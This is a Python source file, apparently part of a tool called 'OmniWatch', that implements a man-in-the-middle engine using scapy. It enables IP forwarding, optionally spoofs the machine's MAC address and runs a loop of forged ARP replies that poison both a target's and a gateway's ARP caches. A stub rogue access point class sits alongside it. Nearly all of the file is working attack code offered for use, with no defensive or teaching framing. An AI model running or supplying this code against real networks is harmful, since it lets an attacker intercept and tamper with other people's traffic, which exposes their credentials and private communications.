"""
OmniWatch Advanced MitM Engine
Handles ARP poisoning, MAC spoofing, and traffic forwarding
"""

import logging
import threading
import time
import signal
from typing import Optional

from scapy.all import ARP, Ether, send, get_if_hwaddr
from scapy.arch import get_if_addr

import config
import utils

logger = logging.getLogger(__name__)


class MitMEngine:
    """
    Advanced Man-in-the-Middle engine with ARP poisoning and traffic forwarding
    """
    
    def __init__(self, gateway_ip: str, target_ip: str, interface: str):
        """
        Initialize MitM engine
        
        Args:
            gateway_ip: Gateway/router IP address
            target_ip: Target device IP address
            interface: Network interface to use
        """
        self.gateway_ip = gateway_ip
        self.target_ip = target_ip
        self.interface = interface
        
        self.attacker_mac = get_if_hwaddr(interface)
        self.gateway_mac = None
        self.target_mac = None
        
        self.poisoning = False
        self.poison_thread = None
        
        logger.info(f"MitM Engine initialized")
        logger.info(f"  Gateway: {gateway_ip}")
        logger.info(f"  Target: {target_ip}")
        logger.info(f"  Interface: {interface}")
        logger.info(f"  Attacker MAC: {self.attacker_mac}")
    
    def prepare_attack(self) -> bool:
        """
        Prepare the system for MitM attack
        
        Returns:
            True if preparation successful
        """
        try:
            logger.info("Preparing MitM attack...")
            
            # Enable IP forwarding
            if not utils.enable_ip_forwarding():
                logger.error("Failed to enable IP forwarding")
                return False
            
            # Change MAC address if configured
            if config.MAC_SPOOF_ENABLED:
                logger.info("Changing MAC address...")
                if not utils.change_mac_address(self.interface):
                    logger.warning("MAC address change failed, continuing...")
                else:
                    self.attacker_mac = get_if_hwaddr(self.interface)
                    logger.info(f"New MAC address: {self.attacker_mac}")
            
            # Resolve target and gateway MAC addresses
            if not self._resolve_mac_addresses():
                logger.error("Failed to resolve MAC addresses")
                return False
            
            logger.info("MitM preparation complete")
            return True
            
        except Exception as e:
            logger.error(f"MitM preparation failed: {e}")
            return False
    
    def _resolve_mac_addresses(self) -> bool:
        """
        Resolve MAC addresses for gateway and target
        
        Returns:
            True if successful
        """
        try:
            from scapy.arch import getmacbyip
            
            logger.info("Resolving MAC addresses...")
            
            try:
                self.gateway_mac = getmacbyip(self.gateway_ip)
                logger.info(f"Gateway MAC: {self.gateway_mac}")
            except Exception as e:
                logger.warning(f"Could not resolve gateway MAC: {e}")
                return False
            
            try:
                self.target_mac = getmacbyip(self.target_ip)
                logger.info(f"Target MAC: {self.target_mac}")
            except Exception as e:
                logger.warning(f"Could not resolve target MAC: {e}")
                return False
            
            return True
            
        except Exception as e:
            logger.error(f"MAC resolution failed: {e}")
            return False
    
    def start_poisoning(self) -> bool:
        """
        Start ARP poisoning attack
        
        Returns:
            True if started successfully
        """
        if self.poisoning:
            logger.warning("Poisoning already active")
            return False
        
        if not self.gateway_mac or not self.target_mac:
            logger.error("MAC addresses not resolved")
            return False
        
        self.poisoning = True
        self.poison_thread = threading.Thread(
            target=self._poison_loop,
            daemon=True
        )
        self.poison_thread.start()
        
        logger.info("ARP poisoning started")
        return True
    
    def _poison_loop(self):
        """
        Main ARP poisoning loop
        Continuously send spoofed ARP packets to maintain the attack
        """
        try:
            while self.poisoning:
                # Poison target ARP cache - make target think attacker is gateway
                self._send_arp_spoof(
                    self.target_ip,
                    self.gateway_ip,
                    self.attacker_mac
                )
                
                # Poison gateway ARP cache - make gateway think attacker is target
                self._send_arp_spoof(
                    self.gateway_ip,
                    self.target_ip,
                    self.attacker_mac
                )
                
                time.sleep(config.ARP_PACKET_INTERVAL)
                
        except Exception as e:
            logger.error(f"Poisoning loop error: {e}")
        finally:
            self.poisoning = False
    
    def _send_arp_spoof(self, dest_ip: str, spoof_ip: str, spoof_mac: str):
        """
        Send a spoofed ARP packet
        
        Args:
            dest_ip: Destination IP to send ARP to
            spoof_ip: IP to spoof (appear to be)
            spoof_mac: MAC to claim ownership of
        """
        try:
            # Create Ethernet frame
            packet = Ether(dst="ff:ff:ff:ff:ff:ff") / ARP(
                op="is-at",  # ARP reply
                pdst=dest_ip,
                psrc=spoof_ip,
                hwsrc=spoof_mac
            )
            
            # Send the packet
            send(packet, iface=self.interface, verbose=False)
            
        except Exception as e:
            logger.debug(f"Failed to send ARP spoof: {e}")
    
    def stop_poisoning(self) -> bool:
        """
        Stop ARP poisoning and restore network
        
        Returns:
            True if successful
        """
        if not self.poisoning:
            logger.warning("Poisoning not active")
            return False
        
        logger.info("Stopping ARP poisoning...")
        self.poisoning = False
        
        # Send re-arping packets to restore ARP tables
        if self.gateway_mac and self.target_mac:
            logger.info("Sending re-arping packets to restore network...")
            
            try:
                # Restore gateway's ARP cache
                for _ in range(3):
                    self._send_arp_spoof(
                        self.gateway_ip,
                        self.target_ip,
                        self.target_mac
                    )
                    time.sleep(0.5)
                
                # Restore target's ARP cache
                for _ in range(3):
                    self._send_arp_spoof(
                        self.target_ip,
                        self.gateway_ip,
                        self.gateway_mac
                    )
                    time.sleep(0.5)
                
                logger.info("Network restored")
            except Exception as e:
                logger.error(f"Re-arping failed: {e}")
        
        # Disable IP forwarding
        utils.disable_ip_forwarding()
        
        # Wait for thread to finish
        if self.poison_thread:
            self.poison_thread.join(timeout=2)
        
        logger.info("ARP poisoning stopped")
        return True
    
    def is_active(self) -> bool:
        """Check if poisoning is active"""
        return self.poisoning
    
    def get_status(self) -> dict:
        """Get current engine status"""
        return {
            "active": self.poisoning,
            "gateway_ip": self.gateway_ip,
            "target_ip": self.target_ip,
            "gateway_mac": self.gateway_mac,
            "target_mac": self.target_mac,
            "attacker_mac": self.attacker_mac,
            "interface": self.interface
        }


class RogueAPEngine:
    """
    Bonus: Rogue AP engine for wireless MitM
    """
    
    def __init__(self, interface: str, ssid: str, channel: int = 6):
        """
        Initialize Rogue AP engine
        
        Args:
            interface: Wireless interface
            ssid: SSID to broadcast
            channel: WiFi channel
        """
        self.interface = interface
        self.ssid = ssid
        self.channel = channel
        self.running = False
        
    def start(self) -> bool:
        """Start rogue AP"""
        try:
            logger.info(f"Starting Rogue AP: {self.ssid} on channel {self.channel}")
            # Implementation would use hostapd
            self.running = True
            return True
        except Exception as e:
            logger.error(f"Failed to start Rogue AP: {e}")
            return False
    
    def stop(self) -> bool:
        """Stop rogue AP"""
        try:
            logger.info("Stopping Rogue AP")
            self.running = False
            return True
        except Exception as e:
            logger.error(f"Failed to stop Rogue AP: {e}")
            return False
